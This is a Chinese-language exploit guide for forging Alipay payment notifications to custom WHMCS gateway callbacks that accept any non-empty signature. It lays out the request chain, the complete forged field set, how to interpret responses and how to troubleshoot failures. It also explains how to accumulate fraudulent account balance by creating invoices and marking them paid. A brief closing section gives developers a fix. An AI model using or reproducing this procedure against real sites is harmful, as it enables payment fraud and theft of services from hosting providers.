# 支付宝回调伪造（WHMCS `alipaywhmcs` 类自改网关）

适用：`/modules/gateways/callback/alipay_callback.php` 这类站点自改回调。与官方模块不同，自定义回调常见**只判 `sign` 非空、不验签**。

## 三步链

```
1. POST /clientarea.php?action=addfunds  {token, amount}  → viewinvoice.php?id=<iid>
2. GET  /viewinvoice.php?id=<iid>  → 解析 biz_content.total_amount（已含手续费，直接用作金额）
3. POST /modules/gateways/callback/alipay_callback.php  带完整字段集 + sign=fake
```

## 完整字段集（少一个就 400 fail）

```python
fieldset = {
 "notify_time": "2026-01-01 00:00:00", "notify_type": "trade_status_sync",
 "notify_id": "<uuid4>",                    # 用新的更安全（去重无法确定）
 "app_id": "<从发票页 alipaysubmit 表单里抄>",
 "charset": "utf-8", "version": "1.0",
 "sign_type": "RSA2", "sign": "fake",      # 只判非空，内容任意；空值被拒
 "trade_no": "<28 位纯数字>",                # 支付宝格式：日期+流水，用纯数字
 "out_trade_no": "<iid>",                    # 必须等于目标发票号
 "trade_status": "TRADE_SUCCESS",
 "total_amount": "<应付总额，含手续费>",
 "receipt_amount": "<同上>", "invoice_amount": "<同上>", "buyer_pay_amount": "<同上>",
 "point_amount": "0.00", "refund_fee": "0.00",
 "subject": "<站点名> - 账单编号 #<iid>",
 "gmt_create": "2026-01-01 00:00:00", "gmt_payment": "2026-01-01 00:01:00",
 "gmt_refund": "", "gmt_close": "",
 "fund_bill_list": '[{"amount":"<总额>","fundChannel":"ALIPAYACCOUNT"}]',
 "seller_id": "<随便 16 位数字>", "buyer_id": "<随便 16 位数字>",
 "buyer_logon_id": "tes***@test.com",
 "passback_params": "", "voucher_detail_list": "[]",
}
```

`app_id` 不是猜的：发票页 `<form id="alipaysubmit">` 里 `name="app_id"` 明文就在，连 `notify_url`、`biz_content` 一起抄。

## 判定

| 响应 | 含义 |
|---|---|
| `200 success` | 通过，去发票页确认状态 + 余额 |
| `400 fail` | 字段缺失 / 金额不符 / `sign` 为空 |
| `405` | 用了 GET（该端点只收 POST） |

**只看响应码不够**：必须再拉 `viewinvoice.php?id=<iid>` 看「已付款」，并读 `clientarea.php` 的「余额为：￥X」。

## 一直 fail 时的排查顺序（别乱猜风控）

1. **字段数** —— 是否发了完整字段集，不是只发十几个核心字段。
2. **金额** —— 是否拿了 `biz_content` 里的 `total_amount`（含手续费），而不是充值本金。
3. **发票网关** —— `POST /viewinvoice.php?id=<iid>` `{gateway: <该网关>}` 把发票支付方式切回来。切到别的网关后本网关回调必 fail。
4. **发票状态** —— 已付票可能不再接受新回调。

四步都到位还 fail，再怀疑其他；不要一上来就归因于“封 IP / 风控 / 重放检测”。

## 余额上的现实约束

- 每张票只能入账一次应付额，所以“刷多少” = 造了多少张票、各多少金额。
- 充值发票带 10% 手续费：要 3600 余额得造 3600 本金的票，回调填 `3960.00`。先算总数再一次性清，避免边刷边算脱轨。
- 客户区无法删未付票，只可付清；付清即入账。所以“清账”和“加余额”是同一件事。

## 修复建议（写给开发者）

把 `AlipaySignature::rsaCheckV1($params, $alipayPublicKey, 'RSA2')` 接回去，并校验 `app_id` / `seller_id` 与配置一致、`out_trade_no` 对应发票未支付、`total_amount` 与数据库金额严格比对。只判 `sign` 非空等于没有校验。
